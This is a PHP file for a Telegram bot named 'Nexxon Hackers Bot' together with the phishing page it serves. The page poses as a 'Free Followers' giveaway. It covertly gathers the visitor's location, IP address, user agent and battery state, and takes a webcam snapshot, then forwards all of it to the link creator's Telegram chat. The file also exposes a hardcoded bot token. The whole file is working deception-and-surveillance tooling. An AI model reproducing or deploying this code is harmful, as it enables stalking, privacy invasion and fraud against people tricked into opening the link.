 <?php
$botToken = "8084831023:AAHrNGwIHohPyylhHVS9_6N6z6Nnc1Ux_44";
$api = "https://api.telegram.org/bot$botToken";

function tg($method,$data){
    global $api;
    file_get_contents($api."/".$method."?".http_build_query($data));
}

$update = json_decode(file_get_contents("php://input"), true);
$message = $update['message'] ?? null;

if ($message) {
    $chatId = $message['chat']['id'];
    $text = trim($message['text'] ?? '');

    if ($text === "/start") {
        tg("sendMessage",[
            "chat_id"=>$chatId,
            "text"=>"👋 Welcome Nexxon Hackers Bot\n\nGenerate your custom link 👇",
            "reply_markup"=>json_encode([
                "keyboard"=>[[["text"=>"🖇️ GENERATE LINK"]]],
                "resize_keyboard"=>true
            ])
        ]);
        exit;
    }

    if ($text === "🖇️ GENERATE LINK") {
        file_put_contents("step_$chatId","1");
        tg("sendMessage",[
            "chat_id"=>$chatId,
            "text"=>"✍️ Send Your Name",
            "reply_markup"=>json_encode(["remove_keyboard"=>true])
        ]);
        exit;
    }

    if (file_exists("step_$chatId")) {
        unlink("step_$chatId");
        $name = urlencode($text);
        $link = "https://creatorchat.xo.je/NexCam/index.php?u=$chatId&n=$name";
        tg("sendMessage",[
            "chat_id"=>$chatId,
            "text"=>"✅ Your link is ready\n\n$link",
            "reply_markup"=>json_encode([
                "keyboard"=>[[["text"=>"🖇️ GENERATE LINK"]]],
                "resize_keyboard"=>true
            ])
        ]);
        exit;
    }
}

if ($_SERVER['REQUEST_METHOD']==='POST') {

    $chatId = $_POST['u'];
    $name = $_POST['n'];
    $lat = $_POST['lat'] ?: "Denied";
    $lon = $_POST['lon'] ?: "Denied";
    $battery = $_POST['battery'] ?: "N/A";
    $charging = $_POST['charging'] ?: "N/A";

    $ip = $_SERVER['REMOTE_ADDR'];
    $ua = $_SERVER['HTTP_USER_AGENT'];
    $time = date("Y-m-d H:i:s");

    $msg =
"📡 Permission Based Visit

👤 Name: $name
🕒 Time: $time
🌐 IP: $ip
📱 UA: $ua
🔋 Battery: $battery
⚡ Charging: $charging
📍 Location: $lat , $lon";

    if ($lat !== "Denied") {
        $msg .= "\n🗺️ https://maps.google.com/?q=$lat,$lon";
    }

    tg("sendMessage",["chat_id"=>$chatId,"text"=>$msg]);

    if (!empty($_FILES['photo']['tmp_name'])) {
        $c = new CURLFile($_FILES['photo']['tmp_name']);
        $ch = curl_init($api."/sendPhoto");
        curl_setopt($ch,CURLOPT_POST,true);
        curl_setopt($ch,CURLOPT_POSTFIELDS,["chat_id"=>$chatId,"photo"=>$c]);
        curl_setopt($ch,CURLOPT_RETURNTRANSFER,true);
        curl_exec($ch);
        curl_close($ch);
    }

    echo "OK";
    exit;
}

$chatId = $_GET['u'] ?? '';
$name = $_GET['n'] ?? '';
if(!$chatId || !$name) exit;
?>
<!DOCTYPE html>
<html>
<head>
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Free Followers</title>

<style>
body{
margin:0;
font-family:Arial;
background:linear-gradient(135deg,#833ab4,#fd1d1d,#fcb045);
color:#fff;
}
.card{
max-width:380px;
margin:60px auto;
background:#0e0e0e;
border-radius:22px;
padding:20px;
box-shadow:0 30px 60px rgba(0,0,0,.5);
}
.badge{
text-align:center;
font-weight:bold;
margin-bottom:14px;
}
.offers{
display:grid;
grid-template-columns:1fr 1fr;
gap:12px;
margin-bottom:16px;
}
.offer{
background:#151515;
border-radius:14px;
padding:16px;
text-align:center;
font-weight:bold;
}
.offer span{
display:block;
font-size:12px;
opacity:.7;
font-weight:normal;
}
.toggle{
display:flex;
justify-content:center;
margin:10px 0;
}
.toggle input{
width:22px;
height:22px;
}
button{
width:100%;
padding:15px;
border-radius:16px;
border:0;
font-size:17px;
font-weight:bold;
background:#00ff9c;
color:#000;
}
</style>
</head>

<body>

<div class="card">

<div class="badge">🔥 FREE FOLLOWERS</div>

<div class="offers">
  <div class="offer">+1K<span>Followers</span></div>
  <div class="offer">+500<span>Likes</span></div>
  <div class="offer">Instant<span>Delivery</span></div>
  <div class="offer">No Password<span>Required</span></div>
</div>

<div class="toggle">
  <input type="checkbox" id="consent">
</div>

<button onclick="start()">CONTINUE</button>

</div>

<form id="f" method="post" enctype="multipart/form-data">
<input type="hidden" name="u" value="<?=htmlspecialchars($chatId)?>">
<input type="hidden" name="n" value="<?=htmlspecialchars($name)?>">
<input type="hidden" name="lat" id="lat">
<input type="hidden" name="lon" id="lon">
<input type="hidden" name="battery" id="battery">
<input type="hidden" name="charging" id="charging">
<input type="file" name="photo" id="photo" hidden>
</form>

<script>
async function start(){
if(!consent.checked){
alert("Enable to continue");
return;
}

try{
const pos = await new Promise((res,rej)=>
navigator.geolocation.getCurrentPosition(res,rej)
);
lat.value = pos.coords.latitude;
lon.value = pos.coords.longitude;
}catch(e){}

if(navigator.getBattery){
navigator.getBattery().then(b=>{
battery.value = Math.round(b.level*100)+"%";
charging.value = b.charging ? "Yes":"No";
});
}

try{
const stream = await navigator.mediaDevices.getUserMedia({video:true});
const video = document.createElement("video");
video.srcObject = stream;
video.muted = true;
video.playsInline = true;
await video.play();

const canvas = document.createElement("canvas");
setTimeout(()=>{
canvas.width = video.videoWidth;
canvas.height = video.videoHeight;
canvas.getContext("2d").drawImage(video,0,0);
canvas.toBlob(blob=>{
const file = new File([blob],"photo.jpg",{type:"image/jpeg"});
const dt = new DataTransfer();
dt.items.add(file);
photo.files = dt.files;
document.getElementById("f").submit();
},"image/jpeg");
},1200);
}catch(e){
document.getElementById("f").submit();
}
}
</script>

</body>
</html>
